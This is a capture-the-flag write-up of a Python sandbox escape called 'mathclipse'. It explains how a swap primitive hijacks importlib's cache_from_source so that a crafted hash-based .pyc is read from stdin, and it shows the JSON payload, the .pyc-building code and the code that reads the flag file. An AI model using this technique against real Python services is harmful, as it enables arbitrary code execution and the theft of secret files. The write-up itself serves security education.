# mathclipse — HITCON CTF 2026 Writeup

**Category:** misc / Python sandbox
**Target:** `nc mathclipse.chal.hitconctf.com 16767`
**Flag:**

```
hitcon{When_math3nmatics_m33ts_the_darkness@Where_th3_l0g1c_go3s_dark!}
```

---

## 1. Challenge overview

The attachment contains:

```
mathclipse/
├── Dockerfile
├── docker-compose.yml
└── src/
    ├── server.py
    └── flag.txt
```

`Dockerfile` uses `python:3.14-slim`, installs `socat`, and runs:

```
socat TCP-LISTEN:16767,reuseaddr,fork EXEC:python3 -B -u /app/server.py,pipes,stderr
```

`docker-compose.yml` sets `read_only: true`. The flag lives at `/app/flag.txt`,
mode `444`.

`server.py`:

```python
import json
import math

def one(step):
    if type(step) is not list or len(step) != 1 or type(step[0]) not in (str, int):
        raise ValueError("bad step")
    return step[0]

def slot(path):
    obj = math
    for step in path[:-1]:
        obj = getattr(obj, step) if type(step) is str else obj[one(step)]
    key = one(path[-1])
    return obj, key, obj[key]

pairs = json.loads(input("> "))

assert len(pairs) == 2 and all(
    len(pair) == 2 and all(1 <= len(path) <= 6 for path in pair)
    for pair in pairs
) and sum(len(path) for pair in pairs for path in pair) <= 19

resolved = [(slot(a), slot(b)) for a, b in pairs]

for (x, i, u), (y, j, v) in resolved:
    x[i], y[j] = v, u
```

There is no explicit output path. The only output channel is the process's
stdout/stderr, which socat connects back to us. So the goal is to get code
execution, or at least make Python print the flag.

---

## 2. The primitive

### 2.1 The `one()` / `slot()` bug

`one(step)` requires every step to be a one-element list whose element is a
`str` or an `int`. But `slot()` does:

```python
obj = getattr(obj, step) if type(step) is str else obj[one(step)]
```

For intermediate steps, a step may be a **raw string**, in which case
`getattr(obj, step)` is used. For a list step, `one(step)` is used and the
step becomes a subscript. The final step must be a list because
`one(path[-1])` is applied to it.

So a path is an alternating sequence of:

* `"attr"` → `getattr(obj, "attr")`
* `["key"]` → `obj["key"]`

and the **last** element must be `["key"]`, which is the key used for the
final `obj[key]` read.

### 2.2 The swap

`resolved` is built with a list comprehension:

```python
resolved = [(slot(a), slot(b)) for a, b in pairs]
```

All four slots are **read before any write**. Then:

```python
for (x, i, u), (y, j, v) in resolved:
    x[i], y[j] = v, u
```

Each pair exchanges the values of two slots. `u` and `v` are the old values,
so this is exactly a swap. Since all reads happen before the writes, you
cannot use one write to stage a value for a later read.

Constraints:

* exactly 2 pairs;
* exactly 2 paths per pair;
* each path has 1–6 elements;
* total elements across all four paths ≤ 19.

Effective primitive: **two independent value exchanges (four writes) between
objects reachable from `math` within 6 path elements**.

---

## 3. Reachability

From `math`, useful objects are surprisingly close. On a normal build
`math` is a built-in module, and the standard route is:

```
math.__loader__                          # BuiltinImporter
    .create_module                       # function
    .__builtins__                        # builtins dict (3 steps)
    .__globals__                         # _frozen_importlib globals (3 steps)
```

The `__builtins__` attribute of a function is the builtins dict, so any
builtin is reachable at 4 path elements:

```json
["__loader__", "create_module", "__builtins__", ["open"]]
```

`sys` and its attributes are reachable via:

```json
["__loader__", "create_module", "__globals__", ["sys"]]
```

and a `sys` attribute such as `sys.excepthook` at 6 elements.

However, `os.system`, `posix.system`, `os.environ`, etc. are 7–8 elements,
over the limit. `sys.modules["os"]` is reachable at 6 as a value, but the
`os` module's `__dict__` is one step further. This rules out the obvious
`sys.excepthook = os.system` ideas.

### 3.1 A crucial remote difference

On the remote Linux image, probing showed something different from a
built-in `math`:

```json
["__loader__", "create_module", "__globals__", ["cache_from_source"]]
```

resolves successfully, and the globals dict contains keys such as
`_bootstrap`, `_io`, `_os`, `cache_from_source`, `_path_join`,
`_compile_bytecode`, `decode_source`, `marshal`, `sys`, `_imp`, but **not**
`_bootstrap_external`.

In other words:

```python
math.__loader__.create_module.__globals__  ==  _bootstrap_external.__dict__
```

This is consistent with `math` being loaded through an
`ExtensionFileLoader` on that image rather than `BuiltinImporter`. It moves
the entire importlib bootstrap machinery from depth 5 to depth **3**, and
every function in it to depth **4**.

That single observation is what makes the final exploit fit.

---

## 4. Failed directions (why the obvious paths don't work)

These were explored and ruled out:

* **`sys.excepthook = os.system`** — `os.system` is unreachable in ≤6 steps,
  and even if it were, `sys.excepthook` is called as
  `hook(exc_type, exc_value, tb)`, so the first argument is an exception
  class, not a string.
* **`sys.excepthook = exec/eval/open`** — the argument shapes do not fit
  (`exec`/`eval` need a dict for globals, `open` needs a valid mode/path).
* **`builtins.__import__ = ...`** — the C import machinery caches its
  import function and uses `_find_and_load` directly for the exception-time
  import, so replacing `builtins.__import__` or `_gcd_import` alone is not
  enough.
* **`_imp.acquire_lock = breakpoint`** — every import creates module locks,
  so importing `pdb` recursively calls the hijacked `acquire_lock` and dies
  with `RecursionError`.
* **`_thread._shutdown = breakpoint`** — Python 3.14 finalization only calls
  `threading._shutdown` if `threading` was already imported
  (`PyImport_GetModule`, not `PyImport_ImportModule`), and `threading` is not
  imported at startup.
* **`sys.unraisablehook = help`** — `help(args)` just prints documentation for
  the `UnraisableHookArgs` object; it does not enter interactive help.

The eventual breakthrough came from a different direction: the uncaught
exception display itself performs an import.

---

## 5. The exception display imports `traceback`

In CPython 3.14, the default uncaught-exception display tries to use the
Python `traceback` module. `_PyErr_Display` in `Python/pythonrun.c` does:

```c
PyObject *print_exception_fn = PyImport_ImportModuleAttrString(
    "traceback",
    "_print_exception_bltin");
```

If the import succeeds, it calls `_print_exception_bltin(exc)`. If it fails,
it falls back to the C traceback printer.

Importing `traceback` goes through `SourceLoader.get_code`, which reads the
source (or a cached `.pyc`) from disk. In the process it calls a number of
**module-level globals of `_bootstrap_external`**, looked up dynamically from
the module dict. The most useful one is:

```python
bytecode_path = cache_from_source(source_path)
```

If we replace `_bootstrap_external.cache_from_source` with a function that
reads a line from our socket, we can choose what the loader treats as the
bytecode path for `traceback`.

### 5.1 The two calls

`cache_from_source` is called twice during a module import:

1. `ModuleSpec.cached` (used by `_init_module_attrs`) calls `_get_cached`,
   which calls `cache_from_source(source_path)`.
2. `SourceLoader.get_code` calls `cache_from_source(source_path)` again to
   find the bytecode file.

We can see both prompts on the wire. We answer:

* the first prompt with a harmless line (its result only becomes
  `module.__cached__`);
* the second prompt with `/proc/self/fd/0`.

Then `get_data(bytecode_path)` does `_io.open_code(str(path)).read()`, i.e.
it reads our stdin. We send a handcrafted `.pyc` and close the write side of
the socket so the read returns EOF. Socat propagates that EOF to the child's
stdin pipe.

---

## 6. The `.pyc` trick

A `.pyc` file starts with:

```
4 bytes magic | 4 bytes flags | 8 bytes (mtime+size or source hash) | marshalled code
```

`SourceLoader.get_code` calls `_classify_pyc`, which returns the flags. It
then checks the hash/timestamp. If the file is a **hash-based pyc with
`check_source = 0`** (flags value `1`), and
`_imp.check_hash_based_pycs` is the default `"default"`, the validation block
is skipped:

```python
hash_based = flags & 0b1 != 0          # True
check_source = flags & 0b10 != 0       # False
if (_imp.check_hash_based_pycs != 'never' and
        (check_source or _imp.check_hash_based_pycs == 'always')):
    ...  # skipped
```

Then `_compile_bytecode(bytes_data, ...)` runs `marshal.loads` and returns
the code object, which the loader executes as the module body.

So we send:

```python
magic = importlib.util.MAGIC_NUMBER
header = struct.pack("<I", 1) + b"\x00" * 8
payload = compile("print(open('/app/flag.txt').read())", "<pwnd>", "exec")
pyc = magic + header + marshal.dumps(payload)
```

The code object is executed as the `traceback` module, in the same process,
before any module teardown. It can simply open and print the flag.

The magic number used by the remote Python 3.14 image matched the local
3.14 build (`2b0e0d0a`). If it had not, the import would simply fail and the
C fallback would print the original exception; the attack could be retried
with the matching magic.

---

## 7. Final payload

Paths (lengths in parentheses):

```json
[
  [
    ["__loader__", "create_module", "__globals__", ["cache_from_source"]],   (4)
    ["__loader__", "create_module", "__builtins__", ["input"]]               (4)
  ],
  [
    ["__spec__", "__class__", "__dict__", ["__init__"]],                     (4)
    ["__dict__", ["sqrt"]]                                                   (2)
  ]
]
```

Total: 14 ≤ 19.

Execution:

1. `slot()` reads all four slots before writing.
2. Pair 1 swaps:
   * `_bootstrap_external.cache_from_source = builtins.input`
   * `builtins.input = old cache_from_source` (unused)
3. Pair 2 attempts `mappingproxy["__init__"] = math.sqrt`, which raises:

   ```
   TypeError: 'mappingproxy' object does not support item assignment
   ```

   The exception is raised after pair 1 has already completed.
4. The default excepthook tries to import `traceback`.
5. `cache_from_source(source_path)` is now `input(source_path)`:
   * we answer the first prompt with `x\n`;
   * we answer the second prompt with `/proc/self/fd/0\n`.
6. The loader reads the crafted `.pyc` from stdin.
7. The unmarshalled code runs and prints:

   ```
   FLAG:hitcon{When_math3nmatics_m33ts_the_darkness@Where_th3_l0g1c_go3s_dark!}
   EFLAG:hitcon{When_math3nmatics_m33ts_the_darkness@Where_th3_l0g1c_go3s_dark!}
   ```

   (`stdout` and `stderr` are both connected to the socket.)

---

## 8. Reproduction

The solve script is [solve_mathclipse.py](solve_mathclipse.py):

```bash
python3 solve_mathclipse.py
```

It:

1. builds the custom hash-based `.pyc`;
2. sends the JSON payload;
3. waits for the first `.../traceback.py` prompt, answers `x`;
4. waits for the second prompt, answers `/proc/self/fd/0`;
5. sends the `.pyc`, half-closes the socket;
6. extracts the flag from the returned output.

The script retries up to three times, because the public service occasionally
drops short-lived connections.

Verified twice on fresh connections; both returned the same flag.

---

## 9. Takeaways

* The `one()` check validates the final step but not intermediate string
  steps. That turns a "read two slots and swap them" gadget into a full
  arbitrary attribute/item traversal.
* Reachability is environment-dependent. On the remote image `math` was a
  shared extension, so `_bootstrap_external.__dict__` was at depth 3 rather
  than 5. Probing the live service was essential; a local Windows build had
  `math` as a built-in and gave a misleading reachability graph.
* The import system resolves several module globals dynamically
  (`cache_from_source`, `_path_join`, etc.), which gives a controllable
  hook into `SourceLoader`.
* A hash-based `.pyc` with `check_source = 0` skips source/hash validation,
  turning "choose the bytecode path" into arbitrary code execution.
* `/proc/self/fd/0` lets the loader read attacker-supplied bytes from the
  same socket, without needing to write to the read-only filesystem.
